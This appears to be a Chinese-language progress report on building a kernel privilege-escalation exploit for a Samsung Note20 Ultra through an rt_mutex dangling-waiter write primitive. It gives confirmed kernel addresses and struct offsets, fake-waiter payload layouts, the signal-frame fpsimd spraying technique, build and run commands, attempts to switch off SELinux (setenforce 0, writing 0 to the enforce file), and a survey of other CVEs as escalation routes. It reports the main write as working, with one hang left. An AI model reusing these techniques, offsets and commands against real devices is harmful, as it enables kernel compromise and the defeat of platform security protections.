# Note20U 提权技术报告（GhostLock / CVE-2026-43499 类 rt_mutex 写原语）

> 设备：三星 Note20 Ultra（SM-N9860 / c2q / 骁龙 865 / Android 13 / 内核 4.19.113-964403）
> serial `REDACTED_SERIAL` · 工作目录 `C:\Users\SuperUser\Downloads\kernel_test` · exploit 源码 `note20u\dby-n9860\`

---

## 1. 概述

本报告总结对 Note20U 实施「rt_mutex waiter 悬垂指针写原语」提权的全过程，包括：

- **已打通的确定性成果**：写原语完整走到 `rb_erase_cached`（dequeue 阶段）
- **一个不可在用户态修复的竞态**：涂针（fpsimd 恢复拷贝）非确定性落地失败
- **根因**：Note20U 内核栈几何中 fpsimd 拷贝目标与 waiter 之间只有 **0x10** 的紧间隙（参考机型 OPPO 为 **0xe8**）

---

## 2. 环境与工具

| 项 | 值 |
|---|---|
| 设备 | SM-N9860 / c2q / 骁龙 865 / Android 13 / 内核 4.19.113-964403 |
| vmlinux | `note20u\out\n986\vmlinux.elf` |
| 反汇编/nm | `android-ndk-r28c\toolchains\llvm\prebuilt\windows-x86_64\bin\`（`llvm-objdump` / `llvm-nm`）|
| 交叉编译 | `aarch64-linux-android35-clang++.cmd` |
| adb | `S9180-临时Root-便携包\bundle\adb\adb.exe` |
| Python | `C:\Users\SuperUser\.dsh\dsh-runtimes\dsh-primary-runtime\dependencies\python\python.exe` |

编译命令：

```
clang++ -std=c++20 -O2 -static -include compat.h \
  main.cpp carrier.cpp spray.cpp tools.cpp kslide.cpp init_addrs.cpp \
  prim/prim.cpp prim/misc.cpp signal/sig_handler.cpp signal/setup_sig.cpp \
  -o dby_carrier
```

运行 env：`PAD_TEST=1 SKIP_ADDR_GUARD=1 DELTA=<us> LOCK_TIMEOUT_MS=1000` + 模式（`TASKSWALK` / `ZWRITE` / `CREDPATCH` / `SELFCHK`）。

---

## 3. 关键符号 / 偏移（已确认）

```
init_cred                  = 0xffffff800a4df0d0   ← Note20U 上位于只读 .rodata
selinux_enforcing          = 0xffffff800a4df200
init_task                  = 0xffffff800ac2f9c0
rt_mutex_adjust_prio_chain = 0xffffff8008146ca4
rt_mutex_adjust_pi         = 0xffffff8008146bec
__sched_setscheduler       = 0xffffff80080fbdfc
rb_erase_cached            = 0xffffff800997ba1c
rb_insert_color_cached     = 0xffffff800997b8d4
```

链内关键偏移（相对 `rt_mutex_adjust_prio_chain` 起始）：

```
L585  raw_spin_trylock   = +0x2d4   ← 读 waiter->lock(0x38) 后对锁自旋
L664  rt_mutex_dequeue   = +0x330   ← 调 rb_erase_cached
```

其它：

```
PAD_OFFSET      = 0x40181e0000
DIRECT_MAP_BASE = 0xffffffc000000000

task_struct : cred@0x7f8  real_cred@0x7f0  comm@0x800
              pi_blocked_on@0x8f8  pi_lock@0x8c8  prio@0xac
rt_mutex_waiter : tree_entry@0x00(0x18)  pi_tree_entry@0x18
              task@0x30  lock@0x38  prio@0x40  deadline@0x48
```

---

## 4. 方法论突破：panic 日志可读（本轮最有价值的工具）

之前每次 panic 后只能看到设备重启，无法定位崩溃 PC。本轮发现：

- `/data/log/dumpstate_lastkmsg_*.log.gz`（含 `dumpstate_latest_lastkmsg.log.gz`）
- shell（uid 2000）在 `log` 组（1007）可读
- 文件实为 ZIP，内含 `dumpstate_lastkmsg.lst`（真正的 last_kmsg 文本）

用法：

```
adb pull /data/log/dumpstate_latest_lastkmsg.log.gz
# Python zipfile 读 dumpstate_lastkmsg.lst
# grep "Unable to handle|pc :|lr :|x0 :|x25:" 找 panic PC 与寄存器
```

凭它解决了三个历史卡点：

1. **panic PC**：从「dequeue 走到了」纠正为「L585 trylock 崩溃」（`lr=chain+0x2d4`）
2. **WAITER_IDX**：从 X25 内存转储量出 = 2（见 §6）
3. **init_cred 只读**：`write to read-only memory at ffffff800a4df0d8` 直指 cred 写撞只读段

---

## 5. 写原语机制与确定性进展

### 5.1 机制

触发（本会话已对齐 ghostlock Note20U block 路径）：
`futex_lock_pi(f_chain2)` 阻塞到 W 拥有的锁 → `task_blocks_on_rt_mutex` → `rt_mutex_adjust_prio_chain`，
内核在链上读到 `task->pi_blocked_on` 指向的假 `rt_mutex_waiter`（悬垂指针），走到：

- **L585** `raw_spin_trylock(&lock->wait_lock)`：读 `waiter->lock`（layout 的 `[7]`）
- **L664** `rt_mutex_dequeue`：调 `rb_erase_cached`，触发寄生写

> 注：此前用 `sched_setattr` → `rt_mutex_adjust_pi` 也能到 chain，但 ghostlock 注释指出 Note20U 上
> 「sched_setattr 的调度器 PI 传播被三星掏空」，改走 `futex_lock_pi` block 路径更稳。两者现象一致（都不是 0 字节的根因）。

### 5.2 布局（tools.cpp `update_waiter_layout`）

```
layout0 : [0]=(VICTIM-8)|1, [1]=PAYLOAD, [2]=0, [6]=INIT_TASK, [7]=LOCK, [8]=130
layout1 : [0]=PAYLOAD,      [1]=0,       [2]=VICTIM, [6]=INIT_TASK, [7]=LOCK, [8]=130, [9]=0  (cred/read 写)
layout2 : [0]=VICTIM-8,     [1]=0,       [2]=0,      [6]=INIT_TASK, [7]=LOCK, [8]=130         (零写)
```

handler（sig_handler.cpp）：

```
find_vregs → std::fill_n(v, 64, 0xBAB1D011BAB1D011) → memcpy(v+WAITER_IDX, WAITER.data(), WAITER.size()*8) → w_done=true
```

### 5.3 三个关键定位

**① 所有 panic 的真正 PC**

早先（WAITER_IDX 29/30 错误）panic：

```
pc = _raw_spin_trylock+0x1c
lr = rt_mutex_adjust_prio_chain+0x2d4   (= L585 trylock)
x0 = 垃圾（0x6 或 0xbab1d011bab1d011 = fill 的 magic）
```

根因：`rt_waiter->lock`(0x38) 在 -EDEADLK 路径上**从未被内核赋值**（`rt_mutex_init_waiter` 不设 lock，`task_blocks_on_rt_mutex` 没走到），是栈上残留。

**② WAITER_IDX = 2（不是 30/29）**

用 panic 日志的 X25 内存转储：fill 的 magic 从 `0x3cd0` 开始（= vregs 起点 = fpsimd 拷贝目标），waiter 在 `0x3ce0`，差 `0x10` = 2 qword → `WAITER_IDX=2`。

**③ 写原语走到 rb_erase_cached（dequeue）**

TASKSWALK（WAITER_IDX=2，cred 写 layout1）那次 panic：

```
pc = rb_erase_cached+0x94
lr = rt_mutex_adjust_prio_chain+0x330   (= L664 dequeue)
write to read-only memory at ffffff800a4df0d8   (= init_cred+8 的 gid 字段)
```

即 layout1 的寄生写 `*(PAYLOAD+8)=VICTIM` → `*(init_cred+8)=task->cred` 撞只读 init_cred。

---

## 6. 成功那次 X25 铁证（WAITER_IDX=2 几何正确）

成功走到 rb_erase 那次（TASKSWALK）的 X25 转储，waiter = `0xffffff8035bc3ce0`：

```
3cd0  bab1d011 bab1d011   ← magic（fill，vregs[0..1]）
3ce0  0a4df0d0 ffffff80   ← init_cred（layout[0] tree_entry，落点 waiter 0x00 ✓）
3ce8  00000000 00000000   ← rb_right
3cf0  cebb07f8 ffffffc0   ← task->cred（layout[2] rb_left）
3d10  22e0f9c0 ffffffc0   ← INIT_TASK（layout[6]）
3d18  226c0f90 ffffffc0   ← LOCK（layout[7]，落点 waiter 0x38 ✓）
3d20  00000082 00000000   ← 130（layout[8]）
```

布局每个字段都在正确偏移，**几何 100% 正确**。

---

## 7. 竞态根因（最终卡点）

### 7.1 现象

同一套代码，涂针的 LOCK 字段**时而落地、时而没落地**：

- TASKSWALK 那次落上了（走到 rb_erase）
- 后续 CREDPATCH / 重跑：panic 在 trylock，lock = fill 的 magic `0xbab1d011bab1d011`

失败那次（task=0）的 X25：

```
3ce0  97b81e80 ffffffc0   ← 一个指针（不是 init_cred！死帧原始内容）
3d08  bab1d011 bab1d011   ← magic 散落（不是干净的 0x200 块）
```

即失败时 **SIGRETURN 的 fpsimd 恢复根本没把涂好的 vregs 拷到 waiter 位置**。

### 7.2 几何（本会话反汇编确认，WAITER_IDX=2 正确）

waiter 与 fpsimd 拷贝目标都落在 **WAITER 线程的内核栈**上，深度由内核固定栈帧决定：

```
SIGRETURN 帧      = stp[sp,#-0x60]! + sub sp,#0x240 = 0x2a0
fpsimd 拷贝目标   = SIGRETURN sp+0x20（0x808fa1c: add x0,sp,#0x20；0x808fa3c: bl __arch_copy_from_user, mov w2,#0x200）
waiter            = do_futex 帧 sp+0xc0（sys_futex sub sp,#0x70 + do_futex sub sp,#0x1e0）
实测（成功那次 X25）：fpsimd 拷贝目标 0x3cd0 = waiter 0x3ce0 − 0x10
```

gap = **0x10**（= 2 qword = WAITER_IDX=2）。几何 100% 正确（§6 成功那次逐字段对上）。

### 7.3 真正的根因：`__copy_from_user` 非确定 0 字节（几何不是根因）

几何是**对的**，但 `restore_fpsimd_context` 的 `__copy_from_user(&fpsimd.vregs, ctx->vregs, 512)`
非确定地只拷 **128 字节（成功那次）或 0 字节（后续稳定复现）**：

- 128 字节已够覆盖 layout（80 字节，LOCK 在 72 字节），所以成功那次能走到 rb_erase
- 0 字节 = 源地址第一个字节就 fault → 涂针完全没落地 → trylock 读残留 magic 崩溃
- 失败时 `v[16]=4`（拷贝停在 128 字节处）是「0/128」两种形态的铁证

源页是 handler 刚 `fill_n` 过的（驻留），UAO 也支持，`valid_user_regs` 也通过（见 §10），
所以这是内核态在该特定路径上的深层现象，不是几何、不是换页、不是校验。

---

## 8. 本轮尝试的修复（全部无效）

| 方向 | 结果 |
|---|---|
| DELTA 加大 50ms → 1s | ✗（非 consumer 延迟问题）|
| mlock 钉 altstack 页 | ✗（非换页 -EFAULT）|
| W 线程忙等（RUNNING，避开 __schedule）| ✗ |
| MAIN 投递 SIGUSR1（参考机制）| ✗ |
| 换 SVE 载体 | ✗ 硬件不支持（cpuinfo Features 无 `sve`）|
| 去自定义 altstack（走默认栈）| ✗ |
| 参考的 g_want_punch 机制 | ✗ |
| 拉大间隙 | ✗ 内核固定几何，用户态不可改 |

### 附：反汇编关键发现

- SIGRETURN 里有两个 `__arch_copy_from_user`：
  - `0x808f9dc`：16 字节 SVE 头 → `sp+0x8`
  - `0x808fa3c`：**512 字节 fpsimd vregs → `sp+0x20`**（`mov w2,#0x200`）
- SIGRETURN 里 `#0x230/#0x238/#0x240` 其实是 **sp/pc/pstate 拷贝**（regs 循环从 `#0x138` 拷 31 个到 0x228，随后 sp/pc/pstate 在 0x230/0x238/0x240），不是 fpsimd_context
- 真正的 fpsimd_context 在 `sigframe+0x250`（`find_vregs` 实测 magic@`ucp+0x1d0`，size=0x210），vregs 在 `sigframe+0x260 = ucp+0x1e0`，与 `find_vregs` 的 `v-ucp=0x1e0` 一致 → 涂针位置正确
- Note20U 内核编了 SVE 代码（magic `0x4501` + `sve_load_state`），但硬件不支持（Cortex-A77 无 SVE）

---

## 9. 参考案例差异（成功案例对照）

参考 PoC `cve-2026-43499-419-poc`（`pi_attr_419.c`）：

- **无自定义 altstack**（全文无 `sigaltstack`/`ss_sp`/`WANT_PGOFF`/`fadvise`），信号帧在默认栈
- `punch_buf`：WAITER 设 `g_want_punch=1` + 自旋等 `g_patched`；MAIN `tgkill` 后 `while(g_want_punch) spin`
- 涂针是**完整 512 字节 buffer**（`memset` 清零 + `memcpy`），字段在 0xe8 偏移
- 几何注释（L1965）：`S-0x280`=fpsimd、`S-0x198`=waiter、树节点在 payload `0xe8`

---

## 10. 本会话根因排查（2026-12-19，全部证伪）

围绕「fpsimd 恢复 `__copy_from_user` 非确定地拷 128 字节（成功）或 0 字节（失败）」逐一验证：

| 假设 | 结论 | 证据 |
|---|---|---|
| 跨页 fault | ❌ | vregs 在单页内（page off 0x1C0–0x3C0）|
| HARDENED_USERCOPY `__check_object_size` | ❌ | 512B 拷贝前反汇编无 `__check_object_size` 调用 |
| 触发函数（sched_setattr vs futex_lock_pi）| ❌ | 改 block 路径后现象照旧 |
| 投递机制（自投递 vs MAIN 投递）| ❌ | 自投递是另一种失败（`find_vregs` 找不到魔数 → `_exit(1)`）；MAIN 投递能走到 consumer |
| `valid_user_regs` / pstate | ❌ | pstate=0x80001000，`&0x3df==0`（M[4:0]+F+I+A+D 全 0），检查通过 |
| PAN/UAO 没切对 | ❌ | Cortex-A77 支持 UAO（ARM TRM `has_pstate_uao=1` + clang `FEAT_UAO`），toggle 被 patch 成 NOP |
| find_vregs 涂错地方 | ❌ | size=0x210 校验确认真 fpsimd_context，`v-ucp=0x1e0` 与 SIGRETURN 的 vregs 对齐 |

### 关键新事实

1. **valid_user_regs 检查**（0x808c324）：`tst x8,#0x3df` + `cset w0,eq`，要求 pstate 的 M[4:0]+F+I+A+D 全 0。pstate 真实偏移 = `ucp+0x1c0`（=0x80001000，合法）。
2. **CPU 特性**：`mrs ID_AA64MMFR*_EL1` 返回全 0（EL0 被 trap，不可信）；据 ARM 文档 + clang 扩展列表，Cortex-A77 支持 UAO。
3. **find_vregs size 校验**（新增）：`head.size==0x210` 过滤假阳性，实测仍命中 `ucp+0x1d0`（真 fpsimd_context）。
4. **读原语与写原语绑定**：`read_link_direct` 走 `write_link_no_lock_impl`（rb_erase 寄生写），受 0 字节拷贝卡死，无法读内核观察运行时 patch 后的指令（鸡生蛋）。

### 结论

用户态可控的因素已全部排除。0 字节 fault 是 `restore_fpsimd_context` 的 `__copy_from_user(&fpsimd.vregs, ctx->vregs, 512)`
在**源第一个字节**就 fault，而源页是 handler 刚 fill 过的（驻留）、UAO 也支持、`valid_user_regs` 也过。属内核态深层现象，非用户态可修。

---

## 11. 结论与后续

### 确定性成果

1. **panic 日志可读**：`/data/log/dumpstate_lastkmsg_*.log.gz`（ZIP 内 `dumpstate_lastkmsg.lst`）
2. **WAITER_IDX=2**：成功那次 X25 铁证
3. **写原语完整走到 `rb_erase_cached`**（dequeue）
4. **cred 写撞 init_cred 只读**（Note20U 特有，layout1 走不通）
5. **零写(layout2) 是绕过路径**：走 `__rb_change_child` 的 `*(VICTIM)=0`，不碰 init_cred
6. **触发已对齐 ghostlock block 路径**（`futex_lock_pi(f_chain2)`）
7. **几何 100% 正确**（SIGRETURN 帧 0x2a0，fpsimd=waiter−0x10，WAITER_IDX=2）

### 唯一拦路

`restore_fpsimd_context` 的 512 字节 `__copy_from_user` 非确定地拷 0 字节（源第一个字节 fault），
已排除跨页/HARDENED_USERCOPY/触发/投递/valid_user_regs/PAN-UA0/find_vregs 涂错（§10），**用户态不可修**。

### 可能的后续方向（供参考，非本会话验证）

- **找独立读通道**（不经过 rb_erase 涂针），读 `__arch_copy_from_user` 运行时 patch 后的指令 + `far_el1`/`esr_el1`，定位 0 字节 fault 根因
- **换一条涂针路径**：`extra_context` 或其它 signal frame record 的 `copy_from_user`（够得着 waiter 且不撞这条 fault）
- **换固件/换目标**：`N9860ZCSDHYD1` 这条内核有这问题；更早/更晚固件或参考机型（OPPO 4.19.157）没这毛病
- 或转向其它不依赖该竞态的提权面

---

## 12. 从零找路（2026-12-19）：六条公开 PoC 全堵死 + SELinux 三堵墙

### 12.1 设备确切状态

```
内核          4.19.113-964403（构建于 2025-04-21）
安全补丁级别  2025-03-01
Android       13 (API 33)
指纹          samsung/c2qzcx/c2q:13/TP1A.220624.014/N9860ZCSDHYD1:user/release-keys
GPU           Adreno650v3（A6xx，非 A7xx）
SELinux       Enforcing，无 permissive 域，无 su 二进制，shell 无 setcon/dyntransition
```

### 12.2 六条候选 CVE 全部堵死

围绕「2025-03 补丁之后、影响 4.19、有公开 PoC」逐一核实：

| CVE | 入口 | 卡点 |
|---|---|---|
| ghostlock CVE-2026-43499 | sigreturn fpsimd | ✅ **0 字节已解决**（MAP_ANONYMOUS）→ 写原语主写已打通，唯一卡点是收尾循环（见 §12.5）|
| Adreno CVE-2025-21479 | `/dev/kgsl-3d0`（✅可开）| A7xx 漏洞，本机 A650 是 A6xx，不适用 |
| Copy Fail CVE-2026-31431 | AF_ALG socket | ❌ SELinux `neverallowx domain domain (ioctl alg_socket)`，策略里无任何 `alg_socket(create)` |
| keyring CVE-2026-99567 | `add_key` | ❌ 实测 EPERM；公共策略 `key(create)` 只给了 init/vold/modprobe/ueventd，app 域没有 |
| pedit COW CVE-2026-46331 | tc/rtnetlink | 漏洞 4.19.244 才引入，本机 4.19.113 不含 |
| DirtyClone CVE-2026-43503 | IPsec ESP → `netlink_xfrm_socket` | ❌ `netlink_xfrm_socket` 只给 netd/dumpstate，shell/app 都没有 |

### 12.3 SELinux 关闭尝试全部失败（先松绑的思路也不通）

| 尝试 | 结果 |
|---|---|
| `setenforce 0` | Permission denied（需 root）|
| `echo 0 > /sys/fs/selinux/enforce` | Permission denied |
| `su` 二进制 | 不存在（user 版 release-keys）|
| permissive 域 | 公共策略里无 permissive 域 |
| `runcon u:r:untrusted_app:s0` | Permission denied（shell 无 `setcon`）|
| shell domain transition | 只有 `process(getattr/ptrace)`，无 `dyntransition` |

### 12.4 最终结论：原判「无可走之路」已被推翻（ghostlock 0 字节已解决）

本机的防御是环环相扣的闭合口袋：

```
要提权 → 需内核写/任意读写原语
  ↑ 2025-03 后公开 PoC 的入口全被 SELinux neverallow 封死（AF_ALG/keyring/xfrm 只给系统域）
  ↑ ghostlock（唯一入口能进的 sigreturn 涂针）→ 0 字节已解决，写原语主写已打通，只差收尾循环（§12.5）
  ↑ 想先关 SELinux → setenforce/su/permissive/transition 全锁死
  ↑ 硬件代际（A6xx 无 A7xx GPU 洞）+ 补丁级别（2025-03）+ RKP（三星内核代码保护）
```

从 shell（uid 2000）出发，ghostlock（sigreturn 涂针）是**唯一走得通的入口**：0 字节已用 MAP_ANONYMOUS 解决，写原语主写（rb_erase）已确定性打通，当前唯一卡点是写原语写完后的 `rt_mutex_adjust_prio_chain` 收尾循环内核态死循环（见 §12.5）。其余五条 CVE 仍被 SELinux neverallow 封死，SELinux 关闭也仍锁死。

---

## 12.5 ghostlock 0 字节解决 + 写原语收尾循环卡点（2026-12-19 更新）

> 本节推翻 §12.4 的旧结论。完整源码级分析见 `HANDOFF.md` §11。

1. **0 字节拷贝（已解决）**：altstack 走「文件页→COW→匿名页」后，sigreturn fpsimd 的 `__copy_from_user(&fpsimd.vregs, ctx->vregs, 512)` 读到就 fault。改 `signal/setup_sig.cpp` 的 `mmap` 为 `MAP_PRIVATE|MAP_ANONYMOUS`（fd=-1）后，假 waiter 落地，PI 链走到 `rt_mutex_adjust_prio_chain`。
2. **spinlock 死锁（已解决）**：`LINK_LOCK_START` 从 .rodata（wait_lock 非零）改到 .bss 尾部清零（`0xffffff800c34380c`，wait_lock=0）。
3. **rb_erase rebalance 死循环（已解决）**：layout2 的 `right=0` → child=0 → 不进 `__rb_erase_color` 重平衡。
4. **当前卡点（未解决）**：写原语写完后的 `rt_mutex_adjust_prio_chain` 收尾循环内核态死循环。设备端轮询 `/proc/<pid>/stat` 证实 MAIN 卡在内核态 busy-wait（stime 从 9→175），卡在 `rt_mutex_dequeue(rb_erase_cached)` 或 `rt_mutex_enqueue(rb_add_cached)` 内部，没走到 `rtmutex.c:698` 的 `!rt_mutex_owner(lock) return 0` 退出。下一步：内核 printk 插桩（664/685/698 三处）精确定位。

**结论更新**：ghostlock 不是堵死的，是走得通的，已从「0 字节无解」推进到「写原语主写打通、只差收尾循环」。
